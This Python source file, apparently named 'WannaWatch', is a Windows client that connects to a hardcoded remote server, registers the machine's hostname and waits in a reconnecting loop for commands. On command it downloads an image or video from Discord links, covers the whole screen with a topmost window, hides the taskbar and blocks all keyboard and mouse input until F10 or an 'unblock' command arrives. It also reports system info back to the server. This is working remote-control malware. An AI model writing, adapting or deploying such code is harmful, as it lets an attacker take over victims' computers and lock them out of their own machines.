import os
import sys
import time
import ctypes
from ctypes import wintypes
import urllib.request
import tempfile
import subprocess
import threading

user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32

SW_HIDE = 0
SW_SHOW = 5
SW_SHOWMAXIMIZED = 3
VK_F10 = 0x79

blocking = False
block_hwnd = None

class WNDCLASSEX(ctypes.Structure):
    _fields_ = [
        ("cbSize", wintypes.UINT),
        ("style", wintypes.UINT),
        ("lpfnWndProc", wintypes.WNDPROC),
        ("cbClsExtra", wintypes.INT),
        ("cbWndExtra", wintypes.INT),
        ("hInstance", wintypes.HINSTANCE),
        ("hIcon", wintypes.HICON),
        ("hCursor", wintypes.HCURSOR),
        ("hbrBackground", wintypes.HBRUSH),
        ("lpszMenuName", wintypes.LPCWSTR),
        ("lpszClassName", wintypes.LPCWSTR),
        ("hIconSm", wintypes.HICON),
    ]

class MSG(ctypes.Structure):
    _fields_ = [
        ("hwnd", wintypes.HWND),
        ("message", wintypes.UINT),
        ("wParam", wintypes.WPARAM),
        ("lParam", wintypes.LPARAM),
        ("time", wintypes.DWORD),
        ("pt", wintypes.POINT),
    ]

original_wndproc = None

def wndproc(hwnd, msg, wparam, lparam):
    global blocking, block_hwnd
    if msg in (0x0100, 0x0104):
        if wparam == VK_F10:
            print("F10 pressed - unblocking")
            blocking = False
            if block_hwnd:
                user32.DestroyWindow(block_hwnd)
            user32.BlockInput(False)
            hwnd_taskbar = user32.FindWindowW(ctypes.c_wchar_p("Shell_TrayWnd"), None)
            if hwnd_taskbar:
                user32.ShowWindow(hwnd_taskbar, SW_SHOW)
            return 0
        return 0
    elif msg in (0x0010, 0x0002):
        return 0
    return user32.CallWindowProcW(original_wndproc, hwnd, msg, wparam, lparam)

def get_screen_size():
    return user32.GetSystemMetrics(0), user32.GetSystemMetrics(1)

def show_block_screen(url, is_video):
    global blocking, block_hwnd, original_wndproc
    
    temp_dir = tempfile.gettempdir()
    ext = ".mp4" if url.endswith(".mp4") else ".jpg"
    temp_file = os.path.join(temp_dir, "wannawatch_tmp" + ext)
    
    try:
        print(f"Downloading {url}...")
        urllib.request.urlretrieve(url, temp_file)
        print(f"Downloaded to {temp_file}")
    except Exception as e:
        print(f"Download failed: {e}")
        return
    
    blocking = True
    
    if is_video:
        try:
            subprocess.Popen(["cmd", "/c", "start", "", temp_file])
            time.sleep(0.5)
        except:
            pass
    
    wc = WNDCLASSEX()
    wc.cbSize = ctypes.sizeof(WNDCLASSEX)
    wc.lpfnWndProc = ctypes.WINFUNCTYPE(wintypes.LRESULT, wintypes.HWND, wintypes.UINT, wintypes.WPARAM, wintypes.LPARAM)(wndproc)
    wc.hInstance = kernel32.GetModuleHandleW(None)
    wc.lpszClassName = "WannaWatchBlock"
    wc.hbrBackground = user32.GetStockObject(0)
    
    user32.RegisterClassExW(ctypes.byref(wc))
    
    sw, sh = get_screen_size()
    
    block_hwnd = user32.CreateWindowExW(
        0x00000008,
        "WannaWatchBlock",
        "WannaWatch",
        0x800000 | 0x10000000,
        0, 0, sw, sh,
        None, None, None, None
    )
    
    original_wndproc = user32.SetWindowLongW(block_hwnd, -4, ctypes.cast(wc.lpfnWndProc, wintypes.LONG))
    
    user32.SetWindowPos(block_hwnd, -1, 0, 0, 0, 0, 0x0001 | 0x0002)
    user32.ShowWindow(block_hwnd, SW_SHOWMAXIMIZED)
    user32.SetForegroundWindow(block_hwnd)
    user32.SetFocus(block_hwnd)
    
    hwnd_taskbar = user32.FindWindowW(ctypes.c_wchar_p("Shell_TrayWnd"), None)
    if hwnd_taskbar:
        user32.ShowWindow(hwnd_taskbar, SW_HIDE)
    
    user32.BlockInput(True)
    
    msg = MSG()
    while blocking and user32.GetMessageW(ctypes.byref(msg), None, 0, 0):
        user32.TranslateMessage(ctypes.byref(msg))
        user32.DispatchMessageW(ctypes.byref(msg))
    
    hwnd_taskbar = user32.FindWindowW(ctypes.c_wchar_p("Shell_TrayWnd"), None)
    if hwnd_taskbar:
        user32.ShowWindow(hwnd_taskbar, SW_SHOW)
    
    user32.BlockInput(False)
    
    try:
        os.remove(temp_file)
    except:
        pass

def remove_block():
    global blocking, block_hwnd
    blocking = False
    if block_hwnd:
        user32.DestroyWindow(block_hwnd)
    user32.BlockInput(False)
    hwnd_taskbar = user32.FindWindowW(ctypes.c_wchar_p("Shell_TrayWnd"), None)
    if hwnd_taskbar:
        user32.ShowWindow(hwnd_taskbar, SW_SHOW)

if __name__ == "__main__":
    import socket
    
    SERVER_IP = "51.75.118.5"
    PORT = 20343
    
    def connect_and_listen():
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            sock.connect((SERVER_IP, PORT))
            hostname = socket.gethostname()
            sock.send(f"reg|{hostname}|Python\n".encode())
            print(f"Connected to {SERVER_IP}:{PORT}")
            
            buffer = ""
            while True:
                try:
                    data = sock.recv(4096).decode('utf-8', errors='ignore')
                    if not data:
                        break
                    buffer += data
                    while '\n' in buffer:
                        line, buffer = buffer.split('\n', 1)
                        line = line.strip()
                        if not line:
                            continue
                        print(f"Command: {line}")
                        
                        if '|' in line:
                            action, data = line.split('|', 1)
                        else:
                            action = line
                            data = ""
                        
                        if action == "wannapic":
                            url = "https://cdn.discordapp.com/attachments/1490302827770413126/1490792241772494889/image_9.jpg"
                            threading.Thread(target=show_block_screen, args=(url, False)).start()
                            time.sleep(0.5)
                            sock.send(b"result|Block screen displayed\n")
                        elif action == "wannavid":
                            url = "https://cdn.discordapp.com/attachments/1490302827770413126/1490793944395812894/wannawatch.mp4"
                            threading.Thread(target=show_block_screen, args=(url, True)).start()
                            time.sleep(0.5)
                            sock.send(b"result|Block screen displayed\n")
                        elif action == "unblock":
                            remove_block()
                            sock.send(b"result|Screen unblocked\n")
                        elif action == "system_info":
                            info = f"Computer: {socket.gethostname()}\nOS: Windows\n"
                            sock.send(f"system_info|{info}\n".encode())
                        else:
                            sock.send(b"result|OK\n")
                except Exception as e:
                    print(f"Error: {e}")
                    break
        except Exception as e:
            print(f"Connection error: {e}")
        finally:
            sock.close()
    
    print("="*40)
    print("WannaWatch Python Client")
    print("="*40)
    while True:
        connect_and_listen()
        print("Reconnecting in 5s...")
        time.sleep(5)
